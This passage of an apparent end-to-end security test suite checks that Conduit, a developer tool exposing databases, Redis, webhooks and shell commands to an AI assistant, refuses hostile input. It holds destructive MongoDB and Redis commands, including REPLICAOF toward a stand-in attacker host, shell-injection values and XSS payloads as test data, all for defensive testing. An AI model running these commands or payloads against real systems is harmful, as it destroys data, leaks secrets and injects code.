    for (const [conn, query] of reads) {
      const r = await c.mcp('db_read', { connection: conn, query });
      assert.match(r.text, /connect|refused|error sending request/i, `${conn}: an ordinary read did not get past the check: ${query}: ${r.text.slice(0, 200)}`);
    }
    const mongo = [
      '{"command":{"drop":"users"}}',
      '{"command":{"dropDatabase":1}}',
      '{"command":{"delete":"users","deletes":[{"q":{},"limit":0}]}}',
      '{"command":{"update":"users","updates":[{"q":{},"u":{"$set":{"admin":true}}}]}}',
      '{"command":{"insert":"users","documents":[{}]}}',
      '{"command":{"findAndModify":"users","query":{},"remove":true}}',
      '{"command":{"createUser":"x","pwd":"x","roles":["root"]}}',
      '{"command":{"eval":"db.dropDatabase()"}}',
      '{"command":{"mapReduce":"users","map":"function(){}","reduce":"function(){}","out":"x"}}',
      '{"command":{"aggregate":"users","pipeline":[{"$out":"stolen"}],"cursor":{}}}',
      '{"collection":"users","pipeline":[{"$merge":{"into":"stolen"}}]}',
      '{"collection":"users","pipeline":[{"$facet":{"a":[{"$out":"x"}]}}]}',
      '{"collection":"users","pipeline":[{"$lookup":{"from":"x","pipeline":[{"$merge":"y"}],"as":"z"}}]}',
      '{"collection":"users","pipeline":[{"$unionWith":{"coll":"x","pipeline":[{"$out":"y"}]}}]}',
      '{"command":{"DROP":"users"}}',
      // JavaScript on the server, which can hold it for as long as it likes
      '{"collection":"users","filter":{"$where":"sleep(100000) || true"}}',
      '{"collection":"users","pipeline":[{"$match":{"$expr":{"$function":{"body":"function(){}","args":[],"lang":"js"}}}}]}',
      '{"collection":"users","pipeline":[{"$group":{"_id":1,"x":{"$accumulator":{"init":"function(){}","accumulate":"function(){}","accumulateArgs":[],"merge":"function(){}","lang":"js"}}}}]}',
    ];
    for (const query of mongo) {
      const r = await c.mcp('db_read', { connection: 'mo', query });
      assert.ok(r.error, `mongo: ran ${query}`);
      assert.match(r.text, /not a read|\$out and \$merge|run JavaScript/, `mongo: "${query}" was not refused: ${r.text.slice(0, 200)}`);
    }
  });

  it('refuses every Redis command that writes, blocks, runs code or reconfigures, before connecting', async () => {
    await c.seed({ 'conduit.redis.conns.v3': [{ name: 'r', host: '127.0.0.1', port: '1', password: '', db: '', url: 'redis://127.0.0.1:1', aiRead: true }] });
    const cmds = [
      ['SET', 'k', 'v'], ['set', 'k', 'v'], ['SeT', 'k', 'v'], ['DEL', 'k'], ['UNLINK', 'k'], ['FLUSHALL'], ['FLUSHDB'],
      ['EVAL', 'redis.call("flushall")', '0'], ['EVALSHA', 'x', '0'], ['FCALL', 'f', '0'], ['SCRIPT', 'LOAD', 'x'], ['FUNCTION', 'LOAD', 'x'],
      ['CONFIG', 'SET', 'dir', '/tmp'], ['CONFIG', 'GET', '*'], ['MODULE', 'LOAD', '/tmp/x.so'], ['DEBUG', 'SLEEP', '600'],
      ['SHUTDOWN'], ['REPLICAOF', 'attacker.com', '6379'], ['SLAVEOF', 'attacker.com', '6379'], ['MIGRATE', 'h', '1', 'k', '0', '1'],
      ['KEYS', '*'], ['MONITOR'], ['SUBSCRIBE', 'c'], ['PSUBSCRIBE', '*'], ['BLPOP', 'k', '0'], ['XREAD', 'BLOCK', '0', 'STREAMS', 'k', '$'],
      ['GETDEL', 'k'], ['GETEX', 'k', 'EX', '1'], ['SORT', 'k', 'STORE', 'x'], ['RENAME', 'a', 'b'], ['EXPIRE', 'k', '0'], ['CLIENT', 'KILL', 'TYPE', 'normal'],
      ['ACL', 'SETUSER', 'x', 'on', '>x', '+@all'], ['SAVE'], ['BGSAVE'], ['PFCOUNT', 'k'], ['MULTI'], ['GET\u0000', 'k'], ['GET ', 'k'], ['GеT', 'k'],
    ];
    for (const command of cmds) {
      const r = await c.mcp('redis_read', { connection: 'r', command });
      assert.ok(r.error && /not one of the commands that only read/.test(r.text), `redis: ${JSON.stringify(command)} was not refused: ${r.text.slice(0, 200)}`);
    }
  });

  it('cannot wait on a broker connection or on webhooks the user did not mark', async () => {
    await c.seed({
      'conduit.kafka.conns.v1': [{ name: 'k2', brokers: '127.0.0.1:1' }],
      'conduit.pulsar.conns.v1': [{ name: 'p2', serviceUrl: 'pulsar://127.0.0.1:1', authType: 'none' }],
      'conduit.webhook.aiRead.v1': 'false',
    });
    for (const args of [
      { source: 'kafka', connection: 'k2', topic: 't', timeout_seconds: 1 },
      { source: 'pulsar', connection: 'p2', topic: 't', timeout_seconds: 1 },
      { source: 'webhook', timeout_seconds: 1 },
    ]) {
      const r = await c.mcp('watch', args);
      assert.ok(r.error && /has not let/.test(r.text), `${args.source}: ${r.text.slice(0, 200)}`);
    }
  });

  it('never reads a secret in a message it waits for, and cannot find one out by guessing', async () => {
    await c.seed({
      'conduit.webhook.aiRead.v1': 'true',
      'conduit.envs.v1': { active: 'dev', envs: [{ name: 'dev', vars: [{ name: 'x', value: 'SV-WATCHED-SECRET', secret: true }] }] },
    });
    const hit = await c.raw('/api/webhook/in/cb?api_key=QK-SECRET', {
      method: 'POST',
      port: c.receiverPort,
      headers: { host: `localhost:${c.receiverPort}`, 'content-type': 'application/json', authorization: 'Bearer AH-SECRET' },
      body: '{"access_token":"FT-FRESH-TOKEN","echo":"SV-WATCHED-SECRET","b64":"U1YtV0FUQ0hFRC1TRUNSRVQ=","id":123456789012345678901234}',
    });
    assert.ok(hit.status < 300, `the capture answered ${hit.status}`);
    const r = await c.mcp('watch', { source: 'webhook', look_back_seconds: 60, timeout_seconds: 2 });
    assert.equal(r.json?.found, true, r.text.slice(0, 300));
    for (const leak of ['SV-WATCHED-SECRET', 'FT-FRESH-TOKEN', 'U1YtV0FUQ0hFRC1TRUNSRVQ', 'QK-SECRET', 'AH-SECRET']) {
      assert.ok(!r.text.includes(leak), `watch handed the assistant ${leak}`);
    }
    assert.ok(r.text.includes('123456789012345678901234'), 'a big number lost digits');
    // one character at a time: a wait that matched the hidden text would say what it is
    for (const guess of ['SV-W', 'FT-F', 'QK-S', 'AH-S']) {
      const g = await c.mcp('watch', { source: 'webhook', contains: guess, look_back_seconds: 60, timeout_seconds: 1 });
      assert.equal(g.json?.found, false, `a wait for "${guess}" matched a masked value`);
    }
  });

  it('survives a tool call too large to take, and keeps answering', async () => {
    // answered 413, never a reset: the rest of the body is read before the answer (5 MB once
    // failed now and then with `write ECONNRESET`; 20 MB did so 4 times in 10)
    for (const mb of [5, 20, 20, 20]) {
      const r = await c.mcp('task_add', { title: 'x'.repeat(mb * 1024 * 1024) });
      assert.ok(r.error && r.status === 413 && /too large/.test(r.text), `a ${mb} MB task: ${r.status} ${r.text.slice(0, 200)}`);
    }
    assert.equal((await c.api('/api/ai-panel/tasks')).status, 200, 'the server stopped answering');
    assert.equal((await c.mcp('task_list')).error, false);
  });

  it('cannot run a command that is not marked, changes things, streams, or takes a value that is not plain', async () => {
    await c.seed({
      'conduit.commands.v1': [
        { name: 'free', command: 'echo {{v}}', mode: 'once', aiRun: true },
        { name: 'unmarked', command: 'echo hi', mode: 'once' },
        { name: 'deploy', command: 'echo deploy', mode: 'once', changes: true, aiRun: true },
        { name: 'tail', command: 'echo tail', mode: 'stream', aiRun: true },
        // marked, but each can run a value as code or as a command: never the assistant's
        { name: 'shc', command: 'sh -c "echo {{v}}"', mode: 'once', aiRun: true },
        { name: 'lc', command: 'bash -lc "echo {{v}}"', mode: 'once', aiRun: true },
        { name: 'remote', command: 'ssh localhost "grep {{v}} /etc/hosts"', mode: 'once', aiRun: true },
        { name: 'tool', command: '{{v}} --version', mode: 'once', aiRun: true },
        { name: 'strict', command: 'bash -euo pipefail -c "echo {{v}}"', mode: 'once', aiRun: true },
        { name: 'pager', command: 'git -c core.pager={{v}} log -1', mode: 'once', aiRun: true },
        { name: 'search', command: 'grep -v {{v}} /etc/hosts', mode: 'once', aiRun: true },
      ],
    });
    const listed = (await c.mcp('connections')).json.commands;
    for (const name of ['shc', 'lc', 'remote', 'tool', 'strict', 'pager']) {
      assert.equal(listed.find((x) => x.name === name)?.aiCanRun, false, `${name} is listed as runnable`);
    }
    // an ordinary command stays the assistant's to run
    assert.equal(listed.find((x) => x.name === 'search')?.aiCanRun, true, 'grep -v was flagged');
    for (const name of ['unmarked', 'deploy', 'tail', 'nope', 'FREE', 'free ', 'shc', 'lc', 'remote', 'tool', 'strict', 'pager']) {
      const r = await c.mcp('run_command', { name, params: { v: 'x' } });
      assert.ok(r.error, `ran "${name}"`);
    }
    // a value that is not plain: an option, a substitution, an arithmetic subscript, a newline
    // a value that is not one plain word: an option, shell syntax, a space (a tool's own
    // mini-language: `w /tmp/x` for sed, `!cmd` for a git alias)
    for (const v of ['-rf', '--output=/tmp/x', '$(id)', '`id`', 'a[$(id)]', 'x\nid', 'x\rid', '(id)', '${HOME}', 'x]', 'hi; id', 'a|id', 'a&id', 'a>x', "it's", 'a"b', 'a\\b', '*', '{a,b}', 'w /tmp/x', '!id', 'a b', 'x\tid']) {
      const r = await c.mcp('run_command', { name: 'free', params: { v } });
      assert.ok(r.error && /not a plain value/.test(r.text), `took ${JSON.stringify(v)}`);
    }
    const ok = await c.mcp('run_command', { name: 'free', params: { v: 'svc-a.prod:8080/v1@x' } });
    assert.equal(ok.json?.stdout, 'svc-a.prod:8080/v1@x\n');
  });

  it('masks a secret in what a command prints, and nothing that only looks like one', async () => {
    await c.seed({
      'conduit.envs.v1': {
        active: 'dev',
        envs: [{ name: 'dev', vars: [
          { name: 'x', value: 'RUN-SECRET-123', secret: true },
          { name: 'author', value: 'jiewei' },
          { name: 'sessionTimeout', value: '3600' },
          { name: 'cacheKeyPrefix', value: 'user' },
          { name: '环境', value: 'staging' },
          // named like a credential, but too short to be one the user forgot to mark
          { name: 'token', value: 'short' },
        ] }],
      },
      'conduit.commands.v1': [
        { name: 'say', command: 'printf "%s %s\\n" {{a}} {{b}}', mode: 'once', aiRun: true },
        { name: 'words', command: "printf '%s\\n' 'jiewei 3600 user username staging short credit passenger'", mode: 'once', aiRun: true },
      ],
    });
    const leak = await c.mcp('run_command', { name: 'say', params: { a: 'RUN-SECRET-123', b: 'UlVOLVNFQ1JFVC0xMjM=' } });
    assert.ok(!leak.text.includes('RUN-SECRET') && !leak.text.includes('UlVOLVNFQ1JFVC0xMjM'), leak.text);
    const plain = await c.mcp('run_command', { name: 'words' });
    assert.equal(plain.json?.stdout, 'jiewei 3600 user username staging short credit passenger\n', 'ordinary words were masked');
  });
});

describe('4. A parameter value is never run as code', () => {
  // Every value an attacker (or an injected prompt) could try, in every place a user might put a
  // placeholder. If any marker file appears, a value was run.
  const m = marker('cmd');
  const values = [
    `$(touch ${m})`,
    `\`touch ${m}\``,
    `; touch ${m}`,
    `&& touch ${m}`,
    `| touch ${m}`,
    `\ntouch ${m}`,
    `'; touch ${m}; '`,
    `"; touch ${m}; "`,
    `\\'; touch ${m};#`, // breaks fish's single quotes
    `\\"; touch ${m};#`,
    `\${IFS}touch\${IFS}${m}`,
    `{{b}}`, // a second pass would replace this with b's value
    `x -o * ; touch ${m}`, // splitting and globbing, if the reference were ever unquoted
    `a[$(touch ${m})]`, // an arithmetic subscript
    `$((1))$(touch ${m})`,
    `<(touch ${m})`,
    `>(touch ${m})`,
    `$'\\x3btouch ${m}'`,
    `%0atouch ${m}`,
  ];
  // Each template with the exact output it must print: a value that is split into words,
  // globbed or run would print something else. ${a} is the value as given.
  const templates = [
    ['printf "[%s]" {{a}} {{b}}', (a) => `[${a}][B]`],
    ['printf "[%s]" "{{a}}" "{{b}}"', (a) => `[${a}][B]`],
    ['printf "[%s]" "$(printf %s {{a}})" {{b}}', (a) => `[${a}][B]`],
    ['printf "[%s]" "$(printf %s "{{a}}")" {{b}}', (a) => `[${a}][B]`],
    ["# don't \"say\nprintf '[%s]' {{a}} {{b}}", (a) => `[${a}][B]`],
    ["printf '[%s]' $'x' {{a}} {{b}}", (a) => `[x][${a}][B]`],
    ['x={{a}}; printf "[%s]" "$x" {{b}}', (a) => `[${a}][B]`],
    ['printf "[%s]" {{a}}{{b}}', (a) => `[${a}B]`],
    ['printf "[%s]" "pre {{a}} post" {{b}}', (a) => `[pre ${a} post][B]`],
    ['printf "[%s]" "$(printf %s "$(printf %s {{a}})")" {{b}}', (a) => `[${a}][B]`],
  ];

  it('prints every hostile value as exactly one argument, wherever the placeholder sits', async () => {
    for (const [command, expected] of templates) {
      for (const a of values) {
        const r = await c.api('/api/commands/run', { method: 'POST', body: { command, params: { a, b: 'B' }, timeoutSecs: 10 } });
        assert.ok(!existsSync(m), `RAN CODE: command ${JSON.stringify(command)} with a=${JSON.stringify(a)}: ${r.text.slice(0, 300)}`);
        assert.equal(r.json?.stdout, expected(a), `${JSON.stringify(command)} with a=${JSON.stringify(a)} was split, globbed or changed`);
      }
    }
  });

  it('refuses a placeholder it cannot place safely, and says why', async () => {
    const cases = [
      ["echo '{{a}}'", /single quotes/],
      ["echo $'{{a}}'", /single quotes/],
      ['echo $(( {{a}} + 1 ))', /\$\(\( \)\)/],
      ['echo "$(( {{a}} ))"', /\$\(\( \)\)/],
      ['cat <<EOF\n{{a}}\nEOF', /heredoc/],
      ["cat <<'EOF'\n{{a}}\nEOF", /heredoc/],
      ['echo "unclosed {{a}}', /do not close/],
      ['echo $(printf {{a}}', /do not close/],
      ['echo `printf {{a}}', /do not close|backticks/],
      // where the shell reads the value as an array index or an offset, and evaluates it
      ['x=1; echo "${x:{{a}}}"', /\$\{…\}/],
      ['arr=(1); echo ${arr[{{a}}]}', /\$\{…\}/],
      ['echo ${x:-${y:{{a}}}}', /\$\{…\}/],
      ['echo $[{{a}}+1]', /\$\[…\]/],
      ['(( {{a}} > 1 )) && echo big', /\$\(\( \)\)/],
      // backticks read backslashes and quotes a second time: `\"` there closes the outer quote
      ['echo "`echo \\"{{a}}\\"`"', /backticks/],
      ['echo `printf %s {{a}}`', /backticks/],
    ];
    for (const [command, why] of cases) {
      const r = await c.api('/api/commands/run', { method: 'POST', body: { command, params: { a: `a[$(touch ${m})]` } } });
      assert.equal(r.json?.ok, false, `${command} ran`);
      assert.match(r.json.error, why, command);
      assert.ok(!existsSync(m));
    }
  });

  it('warns, before a run, about a command that can evaluate a value', async () => {
    const page = await c.page(browser, { tab: 'Commands' });
    try {
      const panel = page.getByRole('tabpanel', { name: 'Commands' });
      for (const command of ['eval {{a}}', 'x=1; echo "${x:{{a}}}"', 'echo $[{{a}}]', 'bash -c {{a}}', 'bash -lc "x {{a}}"', 'ssh h "grep {{a}}"', '[[ {{a}} -eq 1 ]]', '[ -v {{a}} ]', 'python3 -c "{{a}}"', '{{a}} --version', '. {{a}}']) {
        await panel.getByRole('textbox', { name: 'Command' }).fill(command);
        await panel.getByText(/can run a value as\s+code/).waitFor({ timeout: 2000 });
      }
      await panel.getByRole('textbox', { name: 'Command' }).fill('echo {{a}}');
      assert.equal(await panel.getByText(/can run a value as\s+code/).count(), 0, 'a plain command warned');
    } finally {
      await page.context().close();
    }
  });

  it('gives a command nothing of what launched Conduit, nor its keys', async () => {
    const r = await c.api('/api/commands/run', { method: 'POST', body: { command: 'env', timeoutSecs: 20 } });
    assert.equal(r.json?.exitCode, 0, r.text.slice(0, 300));
    const env = r.json.stdout;
    assert.ok(env.includes('PATH='), 'no environment at all');
    for (const [what, v] of [['the launcher\'s token', LAUNCH_SECRET], ['the session key', c.session], ['the MCP token', await c.token()]]) {
      assert.ok(!env.includes(v), `a command got ${what}`);
    }
    const conduitNames = env.split('\n').map((l) => l.split('=')[0]).filter((n) => n.startsWith('CONDUIT'));
    assert.deepEqual(conduitNames, [], 'a CONDUIT_ name reached a command it did not set');
  });

  it('starts no command from a plain GET: a link or an image cannot run one', async () => {
    const before = execSync('pgrep -f "^sleep 52.25" | wc -l').toString().trim();
    const old = Buffer.from(JSON.stringify({ command: 'sleep 52.25' })).toString('base64');
    const r = await c.api(`/api/commands/stream?spec=${old}`);
    assert.notEqual(r.status, 200, 'the old spec= form still runs');
    const used = await c.api('/api/commands/start', { method: 'POST', body: { command: 'echo once' } });
    const first = await c.api(`/api/commands/stream?id=${used.json.id}`);
    assert.match(first.text, /event: exit/);
    const again = await c.api(`/api/commands/stream?id=${used.json.id}`);
    assert.match(again.text, /not started, or already ran/, 'a stream id ran twice');
    assert.equal(execSync('pgrep -f "^sleep 52.25" | wc -l').toString().trim(), before);
  });

  it('ends everything a command started: on Stop, on a timeout, and when a run-once command ends', async () => {
    const count = (tag) => Number(execSync(`pgrep -f "^sleep ${tag}" | wc -l`).toString().trim());
    // timeout
    await c.api('/api/commands/run', { method: 'POST', body: { command: 'sleep 61.11 & sleep 61.12; wait', timeoutSecs: 1 } });
    assert.ok(await until(() => count('61.1') === 0), 'a timed-out command left processes running');
    // run once that leaves a background child
    await c.api('/api/commands/run', { method: 'POST', body: { command: '(sleep 62.21 &) ; echo done', timeoutSecs: 10 } });
    assert.ok(await until(() => count('62.21') === 0), 'a finished run-once command left its background child');
    // a stream whose reader goes away (Stop, a closed tab)
    const s = await c.api('/api/commands/start', { method: 'POST', body: { command: 'sleep 63.31 & sleep 63.32; wait' } });
    const ctl = new AbortController();
    const res = await fetch(`${c.base}/api/commands/stream?id=${s.json.id}`, { headers: { cookie: `conduit_session=${c.session}` }, signal: ctl.signal });
    const reader = res.body.getReader();
    await reader.read();
    assert.ok(await until(() => count('63.3') === 2, 10000), 'the stream did not start its children');
    ctl.abort();
    assert.ok(await until(() => count('63.3') === 0), 'closing the stream left processes running');
  });
});

describe('5. Nothing a caller sends is rendered as HTML in the window', () => {
  const PAYLOADS = [
    '<img src=x onerror="document.title=\'PWNED\'">',
    '<svg onload="document.title=\'PWNED\'"></svg>',
    '"><script>document.title="PWNED"</script>',
    'javascript:document.title="PWNED"',
    '<a href="javascript:document.title=\'PWNED\'">x</a>',
  ];
  it('shows a hostile webhook call as text: path, query, headers, body, and the response it got', async () => {
    // the response the receiver sends back is shown under Details too
    await c.api('/api/webhook/config', { method: 'POST', body: { status: 200, contentType: 'text/html', body: PAYLOADS[0] } });
    const page = await c.page(browser, { tab: 'Webhook' });
    const panel = page.getByRole('tabpanel', { name: 'Webhook' });
    // live updates start with the panel
    await panel.getByText('Live', { exact: true }).waitFor({ timeout: 5000 });
    for (const p of PAYLOADS) {
      await c.raw(`/api/webhook/in/${encodeURIComponent(p)}?q=${encodeURIComponent(p)}`, {
        method: 'POST',
        port: c.receiverPort,
        headers: { host: `localhost:${c.receiverPort}`, 'x-evil': p.replace(/[^\x20-\x7e]/g, ''), 'content-type': 'text/html' },
        body: p,
      });
    }
    // every call is there, as text, before any is opened
    const hits = panel.locator('.feed-item');
    assert.ok(await until(async () => (await hits.count()) >= PAYLOADS.length), `only ${await hits.count()} of ${PAYLOADS.length} calls showed`);
    assert.ok((await panel.getByText('<img src=x', { exact: false }).count()) >= 1, 'the payload is not shown as text');
    const details = panel.getByRole('button', { name: 'Details' });
    assert.ok((await details.count()) >= PAYLOADS.length);
    for (let i = 0; i < PAYLOADS.length; i++) await details.nth(i).click();
    await clean(page, 'webhook');
    await page.context().close();
  });

  it('shows hostile text from the assistant as text: tasks, the inbox, notes, summaries, a prepared request’s note, its activity', async () => {
    const page = await c.page(browser, { tab: 'AI' });
    for (const p of PAYLOADS) {
      await c.mcp('task_add', { title: p.slice(0, 300), details: p, topic: p.slice(0, 40), tags: [p.slice(0, 20)], steps: [p] });
      await c.mcp('http_prepare', { url: `http://127.0.0.1:1/${encodeURIComponent(p)}`, note: p, headers: { 'x-a': p } });
      await c.mcp('ask', { title: p.slice(0, 200), question: p, options: [p.slice(0, 400), 'other'], new: true });
      await c.api('/api/ai-panel/notes', { method: 'POST', body: { kind: 'knowledge', title: p.slice(0, 200), body: p } });
      await c.mcp('summary_write', { scope: 'global', body: p });
    }
    await page.getByRole('tab', { name: 'AI', exact: true }).click();
    const ai = page.getByRole('tabpanel', { name: 'AI' });
    const go = (name) => ai.getByRole('navigation', { name: 'AI panel' }).getByRole('button', { name: new RegExp(`^${name}`) }).click();
    await go('Tasks');
    await ai.locator('.task-row').first().waitFor();
    assert.ok((await ai.getByText('<img src=x', { exact: false }).count()) >= 1, 'the tasks are not shown as text');
    // each task opened: its details and steps as text too
    for (let i = 0; i < (await ai.locator('.task-row-main').count()); i++) await ai.locator('.task-row-main').nth(i).click();
    await clean(page, 'tasks');
    await go('Inbox');
    await ai.locator('.inbox-item').first().waitFor();
    assert.ok((await ai.getByText('<img src=x', { exact: false }).count()) >= 1, 'the inbox is not shown as text');
    await clean(page, 'inbox');
    await go('Overview');
    await ai.locator('.ov-card').first().waitFor();
    await clean(page, 'overview and summaries');
    await go('Activity');
    await ai.locator('.call-list li').first().waitFor();
    assert.ok((await ai.getByText('<img src=x', { exact: false }).count()) >= 1, 'the calls are not shown as text');
    const rows = ai.locator('.call-row');
    for (let i = 0; i < Math.min(await rows.count(), 20); i++) await rows.nth(i).click();
    await clean(page, 'activity');
    await go('Sessions');
    await ai.locator('.task-row-main').first().click();
    await clean(page, 'sessions');
    await page.getByRole('tab', { name: 'HTTP', exact: true }).click();
    await clean(page, 'prepared request');
    await page.context().close();
  });

  it('shows a command’s hostile output as text', async () => {
    const page = await c.page(browser, { tab: 'Commands' });
    const panel = page.getByRole('tabpanel', { name: 'Commands' });
    await panel.getByRole('textbox', { name: 'Command' }).fill(`printf '%s\\n' ${PAYLOADS.map((p) => `'${p.replace(/'/g, "'\\''")}'`).join(' ')}`);
    await panel.getByRole('button', { name: 'Run', exact: true }).click();
    await panel.getByText('Exit code 0').waitFor({ timeout: 10000 });
    assert.ok((await panel.getByText('<img src=x', { exact: false }).count()) >= 1, 'the output is not shown as text');
    await clean(page, 'command output');
    await page.context().close();
  });
});

describe('6. Files on disk are the user’s alone', () => {
  it('writes the saved data, the token and the settings owner-only', async () => {
    await c.token();
    await c.seed({ 'conduit.e2e.marker.v1': 'x' });
    await c.api('/api/settings', { method: 'PUT', body: { port: '', webhookPort: '', dataDir: '' } });
    for (const f of ['conduit-data.json', 'conduit-mcp-token', 'conduit-settings.json']) {
      const p = join(c.dir, f);
      assert.ok(existsSync(p), `${f} was not written`);
      const mode = statSync(p).mode & 0o777;
      assert.equal(mode & 0o077, 0, `${f} is readable by others: ${mode.toString(8)}`);
    }
  });

  it('refuses a data folder other accounts can write in, or that is not the user’s', async () => {
    const shared = tempDir('conduit-e2e-group');
    chmodSync(shared, 0o770); // on macOS every account is in the group `staff`
    try {
      for (const [dir, why] of [['/tmp', /other accounts/], [shared, /other accounts/], ['/var/root', /another account|cannot/]]) {
        const r = await c.api('/api/settings', { method: 'PUT', body: { dataDir: dir } });
        assert.equal(r.json?.ok, false, `${dir} was taken`);
        assert.match(r.json.error, why, dir);
      }
    } finally {
      rmSync(shared, { recursive: true, force: true });
    }
  });
});
